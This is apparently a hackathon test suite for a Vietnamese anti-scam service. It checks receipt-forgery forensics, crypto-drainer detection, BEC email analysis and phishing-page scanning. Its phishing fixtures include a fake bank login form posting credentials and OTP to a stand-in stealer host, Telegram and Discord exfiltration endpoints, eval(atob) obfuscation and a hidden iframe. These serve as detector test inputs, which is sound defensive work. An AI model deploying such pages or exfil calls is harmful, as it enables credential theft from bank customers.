import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync, readFileSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { computeEla } from "@hackathon/security-core";
import {
  VN_BANK_RECEIPT_TEMPLATES,
  analyzeReceiptDeepTemplate,
  parseVietnameseAmountWords,
} from "./vn-bank-receipt-templates.js";
import {
  investigateScamGraph,
  listScamGraphCampaigns,
} from "./scam-knowledge-graph.js";
import { analyzeCryptoScam } from "./crypto-scam-inspector.js";
import { analyzeBecEmail } from "./bec-email-forensics.js";
import { analyzeHtmlPhishingDom } from "./html-phishing-dom-analyzer.js";
import { TrustGuardSDK } from "../../sdk/trustguard-sdk.js";

/**
 * MÁY 3 (QUÂN) — HEAVY LAB #4: PHÒNG THÍ NGHIỆM TẠO MẪU TẤN CÔNG & KIỂM THỬ HẠNG NẶNG
 * Chạy: npx.cmd tsx services/anti-scam/src/heavy-lab/heavy-test-suite.ts
 * Sinh tự động 5 bộ mẫu nhị phân/đồ thị thực tế + xác thực 100% Chrome Extension MV3 manifest.json.
 */

function makePngChunk(type: string, data: Uint8Array): Uint8Array {
  const out = new Uint8Array(12 + data.length);
  const view = new DataView(out.buffer);
  view.setUint32(0, data.length, false);
  for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
  out.set(data, 8);
  // CRC placeholder 4 bytes (0)
  return out;
}

/** Mẫu 1: Ảnh PNG chụp màn hình điện thoại sạch (1080x2340, có metadata iTXt gốc, mật độ nén hợp lệ) */
function buildCleanSmartphonePng(width: number, height: number, includeExifChunk: boolean): string {
  const sig = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const ihdrData = new Uint8Array(13);
  const ihdrView = new DataView(ihdrData.buffer);
  ihdrView.setUint32(0, width, false);
  ihdrView.setUint32(4, height, false);
  ihdrData[8] = 8; // bit depth
  ihdrData[9] = 2; // RGB
  const ihdr = makePngChunk("IHDR", ihdrData);

  const chunks: Uint8Array[] = [sig, ihdr];
  if (includeExifChunk) {
    const itxtPayload = new TextEncoder().encode("XML:com.apple.screenshot\0\0\0\0iOS Screenshot Exif ICC_PROFILE");
    chunks.push(makePngChunk("iTXt", itxtPayload));
  }

  // Tạo dữ liệu IDAT đủ lớn (> 0.04 byte/pixel cho kích thước thử nghiệm 450x960 ~ 25KB)
  const payloadSize = Math.max(20_000, Math.ceil(width * height * 0.06));
  const idatData = new Uint8Array(payloadSize);
  for (let i = 0; i < payloadSize; i++) idatData[i] = (i * 31 + 17) & 0xff;
  chunks.push(makePngChunk("IDAT", idatData));
  chunks.push(makePngChunk("IEND", new Uint8Array(0)));

  const totalLen = chunks.reduce((s, c) => s + c.length, 0);
  const full = new Uint8Array(totalLen);
  let pos = 0;
  for (const c of chunks) {
    full.set(c, pos);
    pos += c.length;
  }
  return Buffer.from(full).toString("base64");
}

/** Mẫu 2: Ảnh JPEG thật gài segment APP13 (8BIM / Adobe Photoshop) & Canva + SOF0 */
function buildPhotoshopCanvaJpeg(): string {
  const soi = Uint8Array.from([0xff, 0xd8]);

  // APP13 Photoshop 8BIM
  const app13Body = new TextEncoder().encode("Photoshop 3.0\x008BIM Adobe Photoshop CC 2026 Canva Export");
  const app13 = new Uint8Array(4 + app13Body.length);
  app13[0] = 0xff;
  app13[1] = 0xed;
  const app13Len = app13Body.length + 2;
  app13[2] = (app13Len >> 8) & 0xff;
  app13[3] = app13Len & 0xff;
  app13.set(app13Body, 4);

  // SOF0 (width=800, height=600 -> landscape sai tỉ lệ smartphone!)
  const sof0 = Uint8Array.from([
    0xff, 0xc0, 0x00, 0x0b, 0x08,
    0x02, 0x58, // height = 600
    0x03, 0x20, // width = 800
    0x01, 0x01, 0x11, 0x00,
  ]);

  const filler = new Uint8Array(15_000);
  for (let i = 0; i < filler.length; i++) filler[i] = (i * 13) & 0xff;
  const eoi = Uint8Array.from([0xff, 0xd9]);

  const total = soi.length + app13.length + sof0.length + filler.length + eoi.length;
  const out = new Uint8Array(total);
  let p = 0;
  for (const part of [soi, app13, sof0, filler, eoi]) {
    out.set(part, p);
    p += part.length;
  }
  return Buffer.from(out).toString("base64");
}

/** Mẫu 3: Buffer RGBA 128x128 bị cắt ghép cục bộ vùng số tiền (2 khối 16x16 sai lệch mạnh) cho computeEla */
function buildTamperedRgbaPair(): {
  width: number;
  height: number;
  originalRgba: Uint8Array;
  recompressedRgba: Uint8Array;
} {
  const width = 128;
  const height = 128;
  const originalRgba = new Uint8Array(width * height * 4);
  const recompressedRgba = new Uint8Array(width * height * 4);

  for (let y = 0; y < height; y++) {
    for (let x = 0; x < width; x++) {
      const idx = (y * width + x) * 4;
      const baseVal = 240;
      originalRgba[idx] = baseVal;
      originalRgba[idx + 1] = baseVal;
      originalRgba[idx + 2] = baseVal;
      originalRgba[idx + 3] = 255;

      // Vùng bị cắt ghép số tiền (x: 32..63, y: 48..63) lệch nén mạnh (+75) so với nền (+1)
      const isTamperedZone = x >= 32 && x < 64 && y >= 48 && y < 64;
      const delta = isTamperedZone ? 75 : 1;
      recompressedRgba[idx] = Math.max(0, baseVal - delta);
      recompressedRgba[idx + 1] = Math.max(0, baseVal - delta);
      recompressedRgba[idx + 2] = Math.max(0, baseVal - delta);
      recompressedRgba[idx + 3] = 255;
    }
  }

  return { width, height, originalRgba, recompressedRgba };
}

async function runHeavyTestSuite(): Promise<void> {
  const results: Array<{ name: string; pass: boolean; detail: string }> = [];
  const check = async (name: string, fn: () => Promise<string> | string) => {
    try {
      const detail = await fn();
      results.push({ name, pass: true, detail });
    } catch (err) {
      results.push({ name, pass: false, detail: err instanceof Error ? err.message : String(err) });
    }
  };

  // TEST 1: Kiểm tra đủ 12 khuôn mẫu ngân hàng/ví VN & ảnh PNG sạch (450x960 ~ tỉ lệ 2.13 iPhone/Android)
  await check("1. Clean Smartphone PNG + 12 VN Bank Templates", async () => {
    assert.equal(VN_BANK_RECEIPT_TEMPLATES.length, 12, "Phải có đúng 12 khuôn mẫu ngân hàng/ví VN");
    const cleanPng = buildCleanSmartphonePng(450, 960, true);
    const res = await analyzeReceiptDeepTemplate({
      fileName: "vcb-receipt-clean.png",
      mimeType: "image/png",
      imageBase64: cleanPng,
      bankNameHint: "Vietcombank",
      transactionRef: "FT261029988776",
      formattedAmountText: "5,000,000 VND",
      claimedAmountVnd: 5_000_000,
      amountInWords: "năm triệu đồng",
      timestampText: "10:25 Thứ Bảy, 12/12/2026",
    });
    assert.equal(res.data.verdict, "AUTHENTIC_LIKELY");
    assert.equal(res.data.exifStrippedDetected, false);
    assert.equal(res.data.matchedBankTemplate?.bankId, "VCB");
    assert.equal(res.data.templateDeviations.length, 0);
    assert.equal(res.data.amountWordsParsedVnd, 5_000_000);
    return `verdict=${res.data.verdict}, score=${res.data.suspicionScore}, bank=${res.data.matchedBankTemplate?.bankName}, deviations=0`;
  });

  // TEST 2: JPEG gài APP13 Photoshop 8BIM + Canva
  await check("2. Forged JPEG with Embedded Photoshop 8BIM & Canva", async () => {
    const forgedJpeg = buildPhotoshopCanvaJpeg();
    const res = await analyzeReceiptDeepTemplate({
      fileName: "mb-chuyenkhoan.jpg",
      mimeType: "image/jpeg",
      imageBase64: forgedJpeg,
      bankNameHint: "MBBank",
    });
    assert.equal(res.data.verdict, "HIGH_FORGERY_RISK");
    assert.ok(res.data.suspicionScore >= 85, `Expected score >= 85, got ${res.data.suspicionScore}`);
    assert.ok(res.data.detectedEditors.includes("Adobe Photoshop"), "Must detect Adobe Photoshop");
    assert.ok(res.data.detectedEditors.includes("Canva"), "Must detect Canva");
    return `verdict=${res.data.verdict}, score=${res.data.suspicionScore}, editors=[${res.data.detectedEditors.join(", ")}]`;
  });

  // TEST 3: Pixel-Level ELA (computeEla) phát hiện vùng cắt ghép cục bộ
  await check("3. Pixel-Level ELA Tampered RGBA Buffer (computeEla)", async () => {
    const probe = buildTamperedRgbaPair();
    const rawEla = computeEla(probe.originalRgba, probe.recompressedRgba, probe.width, probe.height);
    assert.ok(rawEla.anomalousBlockCount >= 2, `Expected >=2 anomalous blocks, got ${rawEla.anomalousBlockCount}`);
    assert.ok(rawEla.tamperingScore >= 55, `Expected tamperingScore >= 55, got ${rawEla.tamperingScore}`);

    const cleanPng = buildCleanSmartphonePng(450, 960, true);
    const deepRes = await analyzeReceiptDeepTemplate({
      fileName: "tcb-ela-tampered.png",
      mimeType: "image/png",
      imageBase64: cleanPng,
      bankNameHint: "Techcombank",
      elaPixelProbe: probe,
    });
    assert.equal(deepRes.data.verdict, "HIGH_FORGERY_RISK");
    assert.ok(
      deepRes.data.templateDeviations.some((d) => d.code === "PIXEL_ELA_LOCAL_TAMPERING"),
      "Must report PIXEL_ELA_LOCAL_TAMPERING",
    );
    return `anomalousBlocks=${rawEla.anomalousBlockCount}, elaScore=${rawEla.tamperingScore}/100, verdict=${deepRes.data.verdict}`;
  });

  // TEST 4: Bill Zalo mất sạch EXIF + sai định dạng mã giao dịch Techcombank + lệch số tiền bằng chữ vs số
  await check("4. EXIF-Stripped Techcombank Receipt (Bad Ref + Currency + Amount Words Mismatch)", async () => {
    const strippedPng = buildCleanSmartphonePng(450, 960, false); // Không có EXIF (giả lập gửi qua Zalo)
    assert.equal(parseVietnameseAmountWords("năm trăm nghìn đồng"), 500_000);

    const res = await analyzeReceiptDeepTemplate({
      fileName: "zalo-bill-reupload.png",
      mimeType: "image/png",
      imageBase64: strippedPng,
      bankNameHint: "Techcombank",
      transactionRef: "TCB-FAKE-999", // Sai chuẩn FT\d{12} của Techcombank
      formattedAmountText: "5.000.000 VNĐ", // Sai dấu phân cách '.' & đơn vị 'VNĐ' thay vì ',' & 'VND'
      claimedAmountVnd: 5_000_000,
      amountInWords: "năm trăm nghìn đồng", // Lệch 500k vs 5tr!
      timestampText: "32/13/2026 25:99", // Ngày giờ bất hợp lệ
    });

    assert.equal(res.data.exifStrippedDetected, true);
    assert.equal(res.data.verdict, "HIGH_FORGERY_RISK");
    assert.ok(res.data.suspicionScore >= 90);
    const codes = new Set(res.data.templateDeviations.map((d) => d.code));
    assert.ok(codes.has("EXIF_STRIPPED_SOCIAL_REUPLOAD"));
    assert.ok(codes.has("REF_FORMAT_MISMATCH"));
    assert.ok(codes.has("THOUSAND_SEPARATOR_MISMATCH"));
    assert.ok(codes.has("CURRENCY_UNIT_MISMATCH"));
    assert.ok(codes.has("AMOUNT_WORDS_VS_NUMBER_MISMATCH"));
    assert.ok(codes.has("TIMESTAMP_FORMAT_OR_INVALID"));
    return `score=${res.data.suspicionScore}, deviations=[${Array.from(codes).join(", ")}]`;
  });

  // TEST 5: Truy vết Đồ thị Mule Ring 3-Hop & Lan truyền Rủi ro (Risk Propagation)
  await check("5. Scam Knowledge Graph 3-Hop BFS & Risk Propagation", () => {
    const catalog = listScamGraphCampaigns();
    assert.equal(catalog.campaigns.length, 5, "Phải có đúng 5 chiến dịch mô phỏng");

    // Nút trung gian 220***9900 có baseRiskScore=45 -> BFS 3-hop phải kéo lan truyền lên >= 75 & thấy nhiều chiến dịch
    const inv = investigateScamGraph({ query: "220***9900", maxHops: 3 });
    assert.equal(inv.matchedSeedNodeId, "ACC-MULE-HUB-01");
    assert.ok(inv.nodes.length >= 10, `Expected >= 10 linked nodes in 3-hop, got ${inv.nodes.length}`);
    assert.ok(inv.edges.length >= 10, `Expected >= 10 edges, got ${inv.edges.length}`);
    assert.ok(inv.propagatedRiskScore >= 75, `Expected propagatedRiskScore >= 75, got ${inv.propagatedRiskScore}`);
    assert.equal(inv.verdict, "BLOCK");
    assert.ok(inv.campaignNames.length >= 3, `Expected >= 3 cross-linked campaigns, got ${inv.campaignNames.length}`);
    return `seed=${inv.matchedSeedNodeId}, nodes=${inv.nodes.length}, edges=${inv.edges.length}, base=45 -> propagated=${inv.propagatedRiskScore}, campaigns=${inv.campaignNames.length}`;
  });

  // TEST 6: Xác thực Chrome Extension Manifest V3 hợp lệ 100% & đủ toàn bộ file
  await check("6. Chrome Extension MV3 Manifest & Asset Integrity Check", () => {
    const here = dirname(fileURLToPath(import.meta.url));
    const extDir = resolve(here, "../../chrome-extension");
    const requiredFiles = [
      "manifest.json",
      "background.js",
      "content.js",
      "popup.html",
      "popup.js",
      "styles.css",
      "test-phishing-page.html",
      "README.md",
    ];
    for (const f of requiredFiles) {
      assert.ok(existsSync(resolve(extDir, f)), `Missing Chrome extension file: ${f}`);
    }

    const manifest = JSON.parse(readFileSync(resolve(extDir, "manifest.json"), "utf8")) as {
      manifest_version: number;
      name: string;
      version: string;
      permissions: string[];
      host_permissions: string[];
      background: { service_worker: string };
      action: { default_popup: string };
      content_scripts: Array<{ matches: string[]; js: string[]; css: string[] }>;
    };

    assert.equal(manifest.manifest_version, 3, "Must be Manifest V3");
    assert.ok(Number(manifest.version.split(".")[0]) >= 2, `Must be >= v2.x, got ${manifest.version}`);
    assert.ok(manifest.permissions.includes("contextMenus"), "Must request contextMenus");
    assert.ok(manifest.host_permissions.includes("http://localhost:4002/*"), "Must allow :4002");
    assert.ok(manifest.host_permissions.includes("http://localhost:4001/*"), "Must allow :4001");
    assert.equal(manifest.background.service_worker, "background.js");
    assert.equal(manifest.action.default_popup, "popup.html");
    assert.ok(manifest.content_scripts[0].js.includes("content.js"));
    assert.ok(manifest.content_scripts[0].css.includes("styles.css"));

    const contentJs = readFileSync(resolve(extDir, "content.js"), "utf8");
    assert.ok(contentJs.includes("chatgpt.com") && contentJs.includes("claude.ai") && contentJs.includes("gemini.google.com"), "Must protect ChatGPT/Claude/Gemini paste");
    assert.ok(contentJs.includes("ANALYZE_HTML_DOM"), "Must send DOM snapshots to /analyze-html-dom");

    const demoPhishHtml = readFileSync(resolve(extDir, "test-phishing-page.html"), "utf8");
    assert.ok(demoPhishHtml.includes("api.telegram.org/botDEMO/sendMessage"), "Demo phishing page must include Telegram exfil test signature");

    return `MV3 v${manifest.version} valid (${manifest.name}), ${requiredFiles.length}/8 files + AI Paste Guard + DOM Kit Scanner verified`;
  });

  // TEST 7: Crypto / Pig-Butchering / Web3 Wallet Drainer (approve MAX_UINT256, Seed Phrase, Thuế 20%)
  await check("7. Crypto Pig-Butchering, Seed Phrase & Web3 Drainer (MAX_UINT256)", () => {
    const drainer = analyzeCryptoScam({
      txDataHex:
        "0x095ea7b3000000000000000000000000deadbeefdeadbeefdeadbeefdeadbeefdeadbeefffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff",
      url: "https://binance-vip.top/airdrop-claim",
    });
    assert.equal(drainer.verdict, "BLOCK");
    assert.ok(drainer.riskScore >= 95);
    assert.equal(drainer.web3Inspection.unlimitedApprovalDetected, true);
    assert.equal(drainer.impersonatedExchange, "Binance");

    const seedTheft = analyzeCryptoScam({
      text: "Vui lòng gửi 12 từ khóa khôi phục (Seed Phrase) ví MetaMask để hỗ trợ mở băng tài khoản.",
    });
    assert.equal(seedTheft.verdict, "BLOCK");
    assert.equal(seedTheft.threatType, "SEED_PHRASE_PRIVATE_KEY_THEFT");
    assert.equal(seedTheft.web3Inspection.seedOrPrivateKeyExposure, true);

    const taxScam = analyzeCryptoScam({
      text: "Sàn okx-pro.xyz cam kết lãi 3%/ngày, bạn cần đóng thuế 20% mới cho rút tiền USDT!",
      claimedDailyReturnPct: 3,
    });
    assert.equal(taxScam.verdict, "BLOCK");
    assert.ok(taxScam.riskScore >= 85);
    assert.equal(taxScam.impersonatedExchange, "OKX");

    return `drainer=${drainer.riskScore}(MAX_UINT256), seedTheft=${seedTheft.riskScore}, tax20%=${taxScam.riskScore}(OKX spoof)`;
  });

  // TEST 8: TrustGuardSDK Signed Decision Token (SHA-256 Canonical JSON + Tamper Check)
  await check("8. TrustGuardSDK Signed Decision Token & Tamper Verification", () => {
    const sdk = TrustGuardSDK.init({
      apiBase: "http://localhost:4002",
      appId: "viettrust-digibank",
      signingKey: "TEST_SIGN_KEY_2026",
    });
    const token = sdk.createSignedDecisionToken({
      action: "PRE_TRANSFER",
      verdict: "BLOCK",
      riskScore: 98,
      riskLevel: "CRITICAL",
      coolingOffSec: 15,
      subjectDigest: "abc123",
    });
    assert.equal(token.signatureSha256.length, 64, "SHA-256 hex must be 64 chars");
    assert.equal(sdk.verifyDecisionToken(token), true, "Valid token must verify true");
    // Giả mạo hạ điểm rủi ro trong canonicalPayload -> chữ ký phải fail!
    const tampered = { ...token, canonicalPayload: token.canonicalPayload.replace("98", "0") };
    assert.equal(sdk.verifyDecisionToken(tampered), false, "Tampered token must fail verification");
    return `decisionId=${token.decisionId.slice(0, 8)}..., sha256=${token.signatureSha256.slice(0, 16)}..., verify=true, tamperReject=true`;
  });

  // TEST 9: Live HTTP Smoke Test GET /sdk/demo-bank, GET /sdk/trustguard.js & POST /api/v1/scam/analyze-crypto-scam
  await check("9. Live HTTP Smoke Test (/sdk/demo-bank, /sdk/trustguard.js, /analyze-crypto-scam)", async () => {
    const testPort = 4095;
    const here = dirname(fileURLToPath(import.meta.url));
    const entryPath = resolve(here, "../index.ts");
    const child = spawn(process.platform === "win32" ? "cmd.exe" : "npx", process.platform === "win32" ? ["/c", "npx", "tsx", entryPath] : ["tsx", entryPath], {
      env: { ...process.env, ANTI_SCAM_PORT: String(testPort) },
      stdio: "ignore",
    });

    try {
      // Chờ server mở cổng (tối đa 5 giây)
      let ready = false;
      for (let i = 0; i < 25; i++) {
        try {
          const h = await fetch(`http://localhost:${testPort}/health`);
          if (h.ok) {
            ready = true;
            break;
          }
        } catch {
          // retry
        }
        await new Promise((r) => setTimeout(r, 200));
      }
      assert.ok(ready, "Anti-Scam server did not start on ephemeral test port");

      const demoRes = await fetch(`http://localhost:${testPort}/sdk/demo-bank`);
      assert.equal(demoRes.status, 200);
      const demoHtml = await demoRes.text();
      assert.ok(demoHtml.includes("VietTrust Digibank") && demoHtml.includes("/sdk/trustguard.js"));

      const jsRes = await fetch(`http://localhost:${testPort}/sdk/trustguard.js`);
      assert.equal(jsRes.status, 200);
      const sdkJs = await jsRes.text();
      assert.ok(sdkJs.includes("TrustGuardSDK") && sdkJs.includes("onBeforeTransferConfirm"));

      const cryptoRes = await fetch(`http://localhost:${testPort}/api/v1/scam/analyze-crypto-scam`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          text: "Sàn binance-vip.top bắt đóng thuế 20% mới cho rút tiền USDT!",
          txMethodName: "setApprovalForAll",
        }),
      });
      assert.equal(cryptoRes.status, 200);
      const cryptoJson = (await cryptoRes.json()) as { success: boolean; data: { verdict: string; riskScore: number } };
      assert.equal(cryptoJson.success, true);
      assert.equal(cryptoJson.data.verdict, "BLOCK");

      // Kiểm thử TrustGuardSDK.preTransferGuard live vào server vừa bật!
      const liveSdk = TrustGuardSDK.init({ apiBase: `http://localhost:${testPort}`, appId: "viettrust-digibank" });
      const liveGuard = await liveSdk.preTransferGuard({
        amountVnd: 9_800_000,
        recipientAccount: "220***9900",
        recipientName: "CAN BO DIEU TRA",
        transferNote: "Chuyển tiền vào tài khoản tạm giữ giữ bí mật tuyệt đối",
      });
      assert.equal(liveGuard.verdict, "BLOCK");
      assert.equal(liveGuard.coolingOffSec, 15);
      assert.equal(liveSdk.verifyDecisionToken(liveGuard.decisionToken), true);

      return `/sdk/demo-bank=200, /sdk/trustguard.js=200, /analyze-crypto-scam=BLOCK(${cryptoJson.data.riskScore}), liveSDK=BLOCK(coolingOff=${liveGuard.coolingOffSec}s)`;
    } finally {
      child.kill("SIGKILL");
      if (process.platform === "win32" && child.pid) {
        spawn("taskkill", ["/pid", String(child.pid), "/T", "/F"], { stdio: "ignore" });
      }
    }
  });

  // TEST 10: BEC Email — CEO Fraud + Reply-To Hijack + SPF/DKIM/DMARC Fail + Double-Extension .pdf.exe
  await check("10. BEC Email Forensics (CEO Fraud + Reply-To Hijack + SPF/DKIM Fail + .pdf.exe)", () => {
    const res = analyzeBecEmail({
      from: "Tổng Giám Đốc <ceo@congty-abc.com.vn>",
      replyTo: "ceo.urgent.2026@gmail.com",
      returnPath: "bounce@mailer-unknown.xyz",
      authenticationResults: "mx.vn; spf=fail; dkim=fail; dmarc=fail",
      subject: "KHẨN: Thanh toán hợp đồng trước 16h",
      body: "Giám đốc đang họp, em chuyển gấp tiền hợp đồng sang số tài khoản mới trước 16h nhé, giữ bí mật!",
      attachments: ["HopDong_ThanhToan_2026.pdf.exe"],
    });
    assert.equal(res.verdict, "BLOCK");
    assert.equal(res.riskScore, 100);
    assert.equal(res.replyToHijacked, true);
    assert.deepEqual(res.authHeaderStatus, { spf: "FAIL", dkim: "FAIL", dmarc: "FAIL" });
    assert.ok(res.dangerousAttachments.includes("HopDong_ThanhToan_2026.pdf.exe"));
    return `verdict=${res.verdict}, score=${res.riskScore}, cat=${res.becCategory}, hijack=${res.replyToHijacked}, flags=${res.redFlags.length}`;
  });

  // TEST 11: BEC Email — Lookalike Partner Domain (Levenshtein 1 char) + Vendor Bank Change + .xlsm
  await check("11. BEC Email Forensics (Lookalike Partner Domain + Vendor Bank Change + .xlsm)", () => {
    const res = analyzeBecEmail({
      from: "accounting@vietc0mbank.com.vn",
      authenticationResults: "spf=softfail; dkim=none; dmarc=none",
      subject: "Thông báo đổi số tài khoản thụ hưởng mới",
      body: "Tài khoản cũ đang kiểm toán, quý công ty vui lòng chuyển sang STK mới theo file đính kèm.",
      attachments: ["BangKe_HoaDon_2026.xlsm", "Invoice_View.html"],
    });
    assert.equal(res.verdict, "BLOCK");
    assert.ok(res.riskScore >= 90);
    assert.equal(res.spoofedTargetDomain, "vietcombank.com.vn");
    assert.equal(res.dangerousAttachments.length, 2);
    return `verdict=${res.verdict}, score=${res.riskScore}, spoofed=${res.spoofedTargetDomain}, badFiles=${res.dangerousAttachments.length}`;
  });

  // TEST 12: BEC Email — Legitimate Corporate Email (SPF/DKIM/DMARC Pass -> ALLOW)
  await check("12. BEC Email Forensics (Clean Corporate Email -> ALLOW)", () => {
    const res = analyzeBecEmail({
      from: "ketoan@vietcombank.com.vn",
      replyTo: "ketoan@vietcombank.com.vn",
      returnPath: "ketoan@vietcombank.com.vn",
      authenticationResults: "mx.vn; spf=pass; dkim=pass; dmarc=pass",
      subject: "Lịch họp định kỳ tháng 12",
      body: "Kính gửi anh/chị lịch họp tổng kết quý 4 vào sáng thứ Hai tuần sau.",
      attachments: ["LichHop_Q4.pdf"],
    });
    assert.equal(res.verdict, "ALLOW");
    assert.equal(res.riskScore, 0);
    assert.equal(res.replyToHijacked, false);
    assert.equal(res.dangerousAttachments.length, 0);
    return `verdict=${res.verdict}, score=${res.riskScore}, spf=${res.authHeaderStatus.spf}`;
  });

  // TEST 13: HTML/DOM Phishing Kit — Telegram Bot Exfil + Brand Title Mismatch + External Form + Obfuscated JS
  await check("13. HTML/DOM Phishing Kit (Telegram Bot Exfil + Vietcombank Title + eval(atob))", () => {
    const fakeHtml = `
      <html><head><title>Vietcombank Digibank - Xác minh bảo mật</title></head>
      <body>
        <form action="https://stealer-host.xyz/collect" method="POST">
          <input type="text" name="username" />
          <input type="password" name="password" />
          <input name="otp" placeholder="Nhập mã OTP" />
        </form>
        <script>
          const u = "https://api.telegram.org/bot77889900:AAFakeDemoSecretToken/sendMessage";
          eval(atob("Y29uc29sZS5sb2coMSk="));
        </script>
      </body></html>
    `;
    const res = analyzeHtmlPhishingDom({
      url: "https://vietcombank.login-verify.top/auth",
      htmlSnapshot: fakeHtml,
    });
    assert.equal(res.verdict, "BLOCK");
    assert.ok(res.riskScore >= 96);
    assert.equal(res.kitType, "TELEGRAM_EXFIL_PHISHING_KIT");
    assert.equal(res.impersonatedBrand, "Vietcombank");
    assert.equal(res.indicators.telegramExfilDetected, true);
    assert.equal(res.indicators.credentialFormDetected, true);
    assert.equal(res.indicators.obfuscatedJsDetected, true);
    assert.ok(res.exfilEndpoints[0].includes("REDACTED_BOT_TOKEN"), "Bot token must be redacted");
    return `verdict=${res.verdict}, score=${res.riskScore}, kit=${res.kitType}, brand=${res.impersonatedBrand}`;
  });

  // TEST 14: HTML/DOM Phishing Kit — Discord Webhook + Hidden iframe + Fake Account-Lock Countdown
  await check("14. HTML/DOM Phishing Kit (Discord Webhook + Hidden iframe + Fake Countdown)", () => {
    const fakeHtml = `
      <html><head><title>VNeID Định Danh Mức 2</title></head>
      <body>
        <iframe src="https://evil.top/clickjack" style="opacity:0;width:0;height:0"></iframe>
        <script>
          fetch("https://discord.com/api/webhooks/1234567890/SecretWebhookDemoToken", { method: "POST" });
          setInterval(() => { document.title = "Tài khoản sẽ tự động khóa sau 00:59"; }, 1000);
        </script>
      </body></html>
    `;
    const res = analyzeHtmlPhishingDom({
      url: "https://vneid-verify.xyz/cap-do-2",
      htmlSnapshot: fakeHtml,
    });
    assert.equal(res.verdict, "BLOCK");
    assert.ok(res.riskScore >= 92);
    assert.equal(res.indicators.discordWebhookDetected, true);
    assert.equal(res.indicators.hiddenIframeDetected, true);
    assert.equal(res.indicators.fakeCountdownDetected, true);
    return `verdict=${res.verdict}, score=${res.riskScore}, kit=${res.kitType}, flags=${res.redFlags.length}`;
  });

  // TEST 15: Live HTTP Smoke Test Phase 6 Routes (/analyze-email, /analyze-html-dom, 3-Scenario /sdk/demo-bank)
  await check("15. Live HTTP Smoke Test Phase 6 (/analyze-email, /analyze-html-dom, 3-Scenario SDK)", async () => {
    const testPort = 4094;
    const here = dirname(fileURLToPath(import.meta.url));
    const entryPath = resolve(here, "../index.ts");
    const child = spawn(
      process.platform === "win32" ? "cmd.exe" : "npx",
      process.platform === "win32" ? ["/c", "npx", "tsx", entryPath] : ["tsx", entryPath],
      { env: { ...process.env, ANTI_SCAM_PORT: String(testPort) }, stdio: "ignore" },
    );

    try {
      let ready = false;
      for (let i = 0; i < 25; i++) {
        try {
          const h = await fetch(`http://localhost:${testPort}/health`);
          if (h.ok) {
            ready = true;
            break;
          }
        } catch {
          // retry
        }
        await new Promise((r) => setTimeout(r, 200));
      }
      assert.ok(ready, "Anti-Scam server did not start for Phase 6 smoke test");

      const emailRes = await fetch(`http://localhost:${testPort}/api/v1/scam/analyze-email`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          from: "CEO <ceo@partner-vn.com>",
          replyTo: "attacker@gmail.com",
          authenticationResults: "spf=fail; dkim=fail; dmarc=fail",
          body: "Giám đốc đang họp, chuyển gấp tiền hợp đồng sang STK mới trước 16h!",
          attachments: ["Invoice.pdf.exe"],
        }),
      });
      assert.equal(emailRes.status, 200);
      const emailJson = (await emailRes.json()) as { success: boolean; data: { verdict: string; riskScore: number } };
      assert.equal(emailJson.success, true);
      assert.equal(emailJson.data.verdict, "BLOCK");

      const demoPhishHtml = readFileSync(resolve(here, "../../chrome-extension/test-phishing-page.html"), "utf8");
      const domRes = await fetch(`http://localhost:${testPort}/api/v1/scam/analyze-html-dom`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          url: "https://vietcombank.login-verify.top/xacminh-otp",
          htmlSnapshot: demoPhishHtml,
        }),
      });
      assert.equal(domRes.status, 200);
      const domJson = (await domRes.json()) as {
        success: boolean;
        data: { verdict: string; kitType: string; indicators: { telegramExfilDetected: boolean } };
      };
      assert.equal(domJson.success, true);
      assert.equal(domJson.data.verdict, "BLOCK");
      assert.equal(domJson.data.indicators.telegramExfilDetected, true);

      const bankDemoHtml = await (await fetch(`http://localhost:${testPort}/sdk/demo-bank`)).text();
      assert.ok(
        bankDemoHtml.includes("data-scenario=\"police\"") &&
          bankDemoHtml.includes("data-scenario=\"quishing\"") &&
          bankDemoHtml.includes("data-scenario=\"crypto25m\"") &&
          bankDemoHtml.includes("verify-table"),
        "Bank SDK demo must have all 3 scenarios & SHA-256 verification table",
      );

      return `/analyze-email=BLOCK(${emailJson.data.riskScore}), /analyze-html-dom=${domJson.data.kitType}, /sdk/demo-bank=3-scenarios+SHA256-table`;
    } finally {
      child.kill("SIGKILL");
      if (process.platform === "win32" && child.pid) {
        spawn("taskkill", ["/pid", String(child.pid), "/T", "/F"], { stdio: "ignore" });
      }
    }
  });

  console.log("=== M3 HEAVY LAB — AUTOMATED FORENSICS, GRAPH & CHROME MV3 TEST SUITE ===");
  let passed = 0;
  for (const r of results) {
    const mark = r.pass ? "PASS" : "FAIL";
    if (r.pass) passed += 1;
    console.log(`[${mark}] ${r.name}\n       -> ${r.detail}`);
  }
  console.log(`=== SUMMARY: ${passed}/${results.length} PASSED ===`);

  if (passed !== results.length) {
    process.exit(1);
  }
}

runHeavyTestSuite().catch((err) => {
  console.error("Heavy test suite crashed:", err);
  process.exit(1);
});
